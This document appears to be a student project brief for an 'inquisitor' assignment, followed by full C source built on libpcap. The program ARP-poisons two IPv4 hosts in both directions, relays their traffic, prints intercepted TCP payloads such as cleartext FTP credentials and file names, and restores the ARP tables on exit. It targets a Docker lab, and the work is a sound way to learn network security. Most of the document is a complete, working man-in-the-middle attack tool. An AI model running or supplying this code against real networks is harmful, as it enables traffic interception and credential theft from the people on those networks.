Since working with raw sockets requires low-level permissions, in this project you will work inside a container or virtual machine.
In case of working with one or several containers, in addition to the code of your program you will include the Dockerfile or docker-compose.yaml as well as a Makefile that start the entire environment without user intervention.
You have to create a program called inquisitor with the following characteristics:
• It must be developed for the Linux platform.
• It must take at least these 4 parameters:
◦ <IP-src>
◦ <MAC-src>
◦ <IP-target>
◦ <MAC-target>
• The program must only work with IPv4 addresses.
• The program should never stop unexpectedly and must handle all input errors.
The test part will be done using the FTP protocol. You must therefore prepare tests for this specific case.

Your program must perform several actions described below:
• It must be able to perform ARP poisoning in both directions (full duplex) and an FTP server should be displayed in real time.
• When the attack is stopped (CTRL+C), the ARP tables will be restored.
Your program should also be able to see the names of files exchanged between a client
You can use the libpcap library to sniff the packets. Therefore, you can use any programming language that implements it (C, C++, Python, etc).
You have to prove that your program works. That’s why you need to prepare a test suite using an FTP connection in addition to the other tests.


## FTP
A file transfer protocol (FTP) port is the numbered gateway through which FTP traffic moves between client and server hosts during a file transfer. By default, port 21 carries the control channel, which delivers user credentials and commands. Port 20 carries data in traditional active mode, while passive mode shifts data to a high-numbered temporary port chosen by the server and reported to the client with the PASV reply.

In active mode, the client specifies its own data connection port for a transfer. It does so by sending a PORT command to the server, and then waiting for the server to initiate the connection on that specified port.
In passive mode, the server specifies the client data port that will be used. The client first sends a PASV command to the server, and the server then provides an IP address and server port number for the data connection. 

> **Note:** FTP normally sends credentials and data unencrypted, unless it’s protected with a secure variant such as FTPS.

## Requirements

- docker, docker compose
- files/ folder in the repo

```sh
cc main.c -lpcap
```

## Note

Get Docker container's IP address and MACAddress
```sh
  docker inspect \
  -f '{{range.NetworkSettings.Networks}}{{.IPAddress}}, {{.MacAddress}}{{end}}' <container_name_or_id>

  # or

  docker inspect <container_name_or_id> | grep IPAddress | tr -d ' ,"'|sort -u
  docker inspect <container_name_or_id> | grep MacAddress | tr -d ' ,"'|sort -u
```

Blocking: start this job and do not return until its done.
Non-blocking: start this job in the background and return immediately

In case of using Sniff as blocking, the program will be stuck inside libpcap, so CTRL+C can't be handled. If non-blocking, Python code will be in control, checks if the procejobss is running and stop it.

sending file
```
docker exec -it ftp-client sh
echo "hi" > /tmp/test.txt && curl -v -T  /tmp/test.txt ftp://username:password@ftp-server/
```

Captured packet
[Ethernet header 14] [IPv4 header 20-60] [TCP header 20-60] [FTP payload]

Ethernet header: 6 dest MAC, 6 src MAC, 2 Ethertype

ARP tables
cat /proc/net/arp

ARP 
[Ethernet header 14] [ ARP 28 [HT 2] [PT 2] [HL 1] [PL 1] [OP 2] [sender MAC 6] [sender IP 4] [target MAC 6] [target IP 4] ]

OP: 1 request, 2 reply


Print dockers' mac address and arp tables from host
```sh
for c in ftp-server ftp-client inquisitor; do
    echo "=== $c ==="
    docker exec "$c" sh -c 'cat /sys/class/net/eth0/address && cat /proc/net/arp'
done
```

Watch client
```sh
docker exec -u 0 ftp-client apk add --no-cache tcpdump
docker exec -u 0 ftp-client tcpdump -ni eth0 arp
```

## References:
[python-libpcap](https://pypi.org/project/python-libpcap/)
[tcpdump man page](https://www.tcpdump.org/pcap.html)
[pcap man page](https://www.tcpdump.org/manpages/pcap.3pcap.html)
[FTP port - by Cerberus](https://www.cerberusftp.com/glossary/ftp-port/)

TO READ: https://www.linusakesson.net/programming/tty/


////////

#include <unistd.h>
#include <stdio.h>
#include <arpa/inet.h>
#include <net/ethernet.h>
#include <pcap/pcap.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <string.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <sys/socket.h>
#include <time.h>
#ifdef __linux__
#include <netinet/ether.h> // only in linux
#endif

#define ETHERNET_HEADER 14
#define MIN_IP_HEADER 20
#define MIN_TCP_HEADER 20

static pcap_t *g_handle = NULL;
volatile sig_atomic_t	g_signal = 0;

typedef struct fwd_ctx{
    pcap_t *handle;
    u_char inq_mac[6];
    u_char src_mac[6];
    u_char targ_mac[6];
    u_char src_ip[4];
    u_char targ_ip[4];
} t_fwd_ctx;

static void put16(u_char *p, uint16_t data){
    // big endian, for 0x0800
    p[0] = (u_char)(data >> 8); // high-byte 08
    p[1] = (u_char)data; // low-byte 00
}

void	sigint_handler(int sig)
{
    g_signal = sig;
    pcap_breakloop(g_handle);
}

int	set_signal_handler() {
	struct sigaction	sa;

	sa.sa_handler = sigint_handler;
	sigemptyset(&sa.sa_mask);
	sa.sa_flags = 0;
	return (sigaction(SIGINT, &sa, NULL));
}

void send_arp_announcement(const u_char claimed_mac[6], const u_char claimed_ip[4]){
    u_char packet[42] = {0};
    char bcast[6] = {0xff, 0xff,0xff,0xff,0xff,0xff};

    memcpy(packet, bcast, 6);
    memcpy(packet + 6, claimed_mac, 6); // ethernet source MAC (attacker)
    put16(packet + 12, ETHERTYPE_ARP);  // ARP

    put16(packet + 14, 1); // Ethernet (1) TODO find number actual
    put16(packet + 16, ETHERTYPE_IP); // IPV4
    packet[18] = 6; // MAC length
    packet[19] = 4; // IP length
    put16(packet + 20, 2); // ARP reply (2)
    memcpy(packet + 22, claimed_mac, 6); // MAC claimed in ARP
    memcpy(packet + 28, claimed_ip, 4); // IP claimed in ARP
    memcpy(packet + 32, bcast, 6); // target mac
    memcpy(packet + 38, claimed_ip, 4); // target ip

    if (pcap_sendpacket(g_handle, packet, sizeof(packet))) // returns 0 on success
        fprintf(stderr, "Couldn't send arp packet: %s\n", pcap_geterr(g_handle));
}

void send_arp_reply(
    const u_char dst_mac[6],
    const u_char src_mac[6],
    const u_char sender_ip[4],
    const u_char target_ip[4]){
    u_char packet[42] = {0};

    memcpy(packet, dst_mac, 6);         // ethernet destination MAC (victim)
    memcpy(packet + 6, src_mac, 6); // ethernet source MAC (attacker)
    put16(packet + 12, ETHERTYPE_ARP);  // ARP

    put16(packet + 14, 1); // Ethernet (1) TODO find number actual
    put16(packet + 16, ETHERTYPE_IP); // IPV4
    packet[18] = 6; // MAC length
    packet[19] = 4; // IP length
    put16(packet + 20, 2); // ARP reply (2)
    memcpy(packet + 22, src_mac, 6); // MAC claimed in ARP (ARP source MAC)
    memcpy(packet + 28, sender_ip, 4); // IP claimed in ARP (ARC source IP)
    memcpy(packet + 32, dst_mac, 6);
    memcpy(packet + 38, target_ip, 4); // victim IP

    if (pcap_sendpacket(g_handle, packet, sizeof(packet))) // returns 0 on success
        fprintf(stderr, "Couldn't send arp packet: %s\n", pcap_geterr(g_handle));
}

// print arp table from /proc/net/arp
void print_arp_table(const char *s){
    char buf[256];
    FILE *f = fopen("/proc/net/arp", "r");
    if (!f){
        perror("Error opening /proc/net/arp");
        return ;
    }
    printf("\n --- ARP TABLE: %s ---\n", s);
    while(fgets(buf, sizeof(buf), f))
        printf("%s", buf);
    fclose(f);
}

/*
    poison both directions
*/
void poison_arp_table(
    const u_char inq_mac[6],
    const u_char src_ip[4],
    const u_char src_mac[6],
    const u_char targ_ip[4],
    const u_char targ_mac[6]) {
    send_arp_reply(src_mac, inq_mac, targ_ip, src_ip);
    send_arp_announcement(inq_mac, targ_ip);
    send_arp_reply(targ_mac, inq_mac, src_ip, targ_ip);
    send_arp_announcement(inq_mac, src_ip);
}

/*
    restore poisoned arp tables both directions
*/
void restore_arp_table(
    const u_char inq_mac[6],
    const u_char src_ip[4],
    const u_char src_mac[6],
    const u_char targ_ip[4],
    const u_char targ_mac[6]) {
    (void)inq_mac;
    send_arp_reply(src_mac, targ_mac, targ_ip, src_ip);
    send_arp_announcement(targ_mac, targ_ip);
    send_arp_reply(targ_mac, src_mac, src_ip, targ_ip);
    send_arp_announcement(src_mac, src_ip);
}

void got_packet(u_char *user, const struct pcap_pkthdr *h, const u_char *bytes){
    t_fwd_ctx *ctx = (t_fwd_ctx *)user;
    if (h->caplen < ETHERNET_HEADER + 20)
        return ;

    /* The ethernet header */
    const struct ether_header *ethernet = (const struct ether_header *)(bytes);
    u_char new_dst[6];
    if (memcmp(ethernet->ether_dhost, ctx->inq_mac, 6)) // check if dest is inquisitor
        return ;
    if (!memcmp(ethernet->ether_shost, ctx->src_mac, 6))
        memcpy(new_dst, ctx->targ_mac, 6);
    else if (!memcmp(ethernet->ether_shost, ctx->targ_mac, 6))
        memcpy(new_dst, ctx->src_mac, 6);
    else
        return;
    
    // forward packet to the correct dest
    u_char fwd[h->caplen];
    memcpy(fwd, bytes, h->caplen); // copy all bytes
    memcpy(fwd, new_dst, 6); // rewrite destination MAC
    memcpy(fwd + 6, ctx->inq_mac, 6); // rewrite source MAC
    if (pcap_sendpacket(ctx->handle, fwd, h->caplen))  // returns 0 on success
        fprintf(stderr, "Couldn't forward packet: %s\n", pcap_geterr(ctx->handle));

    uint16_t ether_type = ntohs(ethernet->ether_type);
    if (ether_type != ETHERTYPE_IP){
        printf("   * Invalid Ethernet type: %hu\n", ether_type);
        return ;
    }
     /* The IP header */
    const struct ip *ip = (const struct ip *)(bytes + ETHERNET_HEADER);
    size_t ip_hlen = (size_t)ip->ip_hl * 4;
    if (ip_hlen < MIN_IP_HEADER || h->caplen < ETHERNET_HEADER + ip_hlen) {
        printf("   * Invalid IP header length: %zu bytes\n", ip_hlen);
        return;
    }
    if (ip->ip_p != IPPROTO_TCP || h->caplen < ETHERNET_HEADER + ip_hlen + MIN_TCP_HEADER) {
        printf("   * Invalid IP protocol: %i\n", ip->ip_p);
        return;
    }
    /* The TCP header */
    const struct tcphdr *tcp = (const struct tcphdr*)(bytes + ETHERNET_HEADER + ip_hlen);
    size_t tcp_hlen = (size_t)tcp->th_off * 4;
    if (tcp_hlen < MIN_TCP_HEADER || h->caplen < ETHERNET_HEADER + ip_hlen + tcp_hlen) {
        printf("   * Invalid TCP header length: %zu bytes\n", tcp_hlen);
        return;
    }
    size_t payload_off = ETHERNET_HEADER + ip_hlen + tcp_hlen;
    /* Packet payload */
    const char *payload = (const char *)(bytes + payload_off);
    size_t payload_len = h->caplen - payload_off;
    if (payload_len){
        printf("Jacked a packet with length of [%zu]\n", payload_len);
        fwrite(payload, 1, payload_len, stdout);
        printf("\n");
    }
}

pcap_if_t *get_dev_eth0(pcap_if_t *device) {
    while (device){
        if (!strcmp("eth0", device->name)){ // eth0 for linux, en0 for mac
            printf("%s:\n", device->name);
            for (pcap_addr_t *a = device->addresses; a; a = a->next) {
                if (a->addr && a->addr->sa_family == AF_INET){
                    struct sockaddr_in *sin = (struct sockaddr_in *)a->addr;
                    char ip[INET_ADDRSTRLEN]; 
                    inet_ntop(AF_INET, &sin->sin_addr, ip, sizeof(ip));
                    printf("  ip: %s\n", ip);
                }
            }
            break ;
        }
        device = device->next;
    }
    return device;
}

pcap_t *get_devices(pcap_if_t **alldevsp){
    char errbuf[PCAP_ERRBUF_SIZE] = {0};

    // find all devices
    if (pcap_findalldevs(alldevsp, errbuf) != 0 || !*alldevsp){
        printf("Error: pcap error in finding devices\n");
        return NULL;
    }
    pcap_if_t *device = get_dev_eth0(*alldevsp);
    if (device == NULL) {
		fprintf(stderr, "Couldn't find default device: %s\n", errbuf);
		return NULL;
	}
    // Open the session
    pcap_t *handle; // Session handle
    handle = pcap_open_live(device->name, BUFSIZ, 1, 1000, errbuf);
    if (handle == NULL)
        fprintf(stderr, "Couldn't open device %s: %s\n", device->name, errbuf);
    return handle;
}

// Compile and apply the filter
int filter_devices(){
    struct bpf_program fp = {0}; // compiled filter expression
    char filter_exp[] = "ip"; // and (tcp port 21 or tcp port 20 or tcp portrange 30000-30009)"; // filter expression

    if (pcap_compile(g_handle, &fp, filter_exp, 0, PCAP_NETMASK_UNKNOWN) == -1) {
        fprintf(stderr, "Couldn't parse filter %s: %s\n", filter_exp, pcap_geterr(g_handle));
        return -1;
    }
    if (pcap_setfilter(g_handle, &fp) == -1){
        pcap_freecode(&fp);
        fprintf(stderr, "Couldn't install filter %s: %s\n", filter_exp, pcap_geterr(g_handle));
        return -1;
    }
    pcap_freecode(&fp);
    return 0;
}

/*
    Get mac address using ioctl with SIOCGIFHWADDR flag.
    Other option is to read sysfs: /sys/class/net/eth0/address .

    REF: https://stackoverflow.com/questions/1779715/how-to-get-mac-address-of-your-machine-using-a-c-program
*/
int get_mac_address(u_char mac[6]){
    struct ifreq ifr;
    int success = -1;

    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_IP);
    if (sock == -1) {
        return -1;
    }
    memset(&ifr, 0, sizeof(ifr));
    strcpy(ifr.ifr_name, "eth0");
    if (ioctl(sock, SIOCGIFFLAGS, &ifr) == -1) {
        close(sock);
        return -1;
    }
    if (ioctl(sock, SIOCGIFHWADDR, &ifr) == 0) {
        success = 0;
        memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
    }
    close(sock);
    return success;
}

void build_context(t_fwd_ctx *ctx, const u_char *inq_mac, const u_char *src_mac, const u_char *targ_mac, const u_char *src_ip, const u_char *targ_ip){
    ctx->handle = g_handle;
    memcpy(ctx->inq_mac, inq_mac, 6);
    memcpy(ctx->src_mac, src_mac, 6);
    memcpy(ctx->targ_mac, targ_mac, 6);
    memcpy(ctx->src_ip, src_ip, 4);
    memcpy(ctx->targ_ip, targ_ip, 4);
}

int main(int ac, char **av){
    if (ac != 5){
        printf("usage: inquisitor ip_src mac_src ip_targ mac_targ\n");
        return 1;
    }
    struct ether_addr *tmp = ether_aton(av[2]);
    // ether_aton returns pointer to tatic buffer overwritten by next call,
    // so it needs to be saved tmp and copied
    if (!tmp){
        printf("Error: invalid MAC address\n");
            return 1;
    }
    struct ether_addr mac_src;
    struct ether_addr mac_targ;
    memcpy(&mac_src, tmp, sizeof(mac_src));
    tmp =  ether_aton(av[4]);
    if (!tmp){
        printf("Error: invalid MAC address\n");
            return 1;
    }
    memcpy(&mac_targ, tmp, sizeof(mac_targ));
    struct in_addr ip_src, ip_targ;
    if (inet_pton(AF_INET, av[1], &ip_src) != 1
        || inet_pton(AF_INET, av[3], &ip_targ) != 1){
            printf("Error: invalid IP address\n");
            return 1;
        }
    pcap_if_t *alldevsp = NULL;
    g_handle = get_devices(&alldevsp);
    pcap_freealldevs(alldevsp);
    if (!g_handle)
        return 1;
    const u_char *src_ip = (const u_char *)&ip_src.s_addr;
    const u_char *targ_ip = (const u_char *)&ip_targ.s_addr;
    const u_char *src_mac = mac_src.ether_addr_octet;
    const u_char *targ_mac = mac_targ.ether_addr_octet;
    u_char inq_mac[6];
    if (get_mac_address(inq_mac) == -1){
        pcap_close(g_handle);
        return 1;
    }
    if (filter_devices()){
        pcap_close(g_handle);
        return 1;
    }
    if (set_signal_handler() == -1){
        perror("Error setting up signal");
        pcap_close(g_handle);
        return 1;
    }
    print_arp_table("before poison");
    t_fwd_ctx ctx;
    build_context(&ctx, inq_mac, src_mac, targ_mac, src_ip, targ_ip);
    // Grab packets in a loop
    time_t last_poison = 0;
    while(!g_signal){
        if (time(NULL) - last_poison >= 1){
            printf("\n------------- poison loop ---------\n");
            poison_arp_table(inq_mac, src_ip, src_mac, targ_ip, targ_mac);
            last_poison = time(NULL);
        }
        if (pcap_dispatch(g_handle, -1, got_packet, (u_char *)&ctx) == PCAP_ERROR_BREAK)
            break ;
    }
    // if g_signal then restore ?
    restore_arp_table(inq_mac, src_ip, src_mac, targ_ip, targ_mac);
    print_arp_table("after restore");
    pcap_close(g_handle); // close session
}
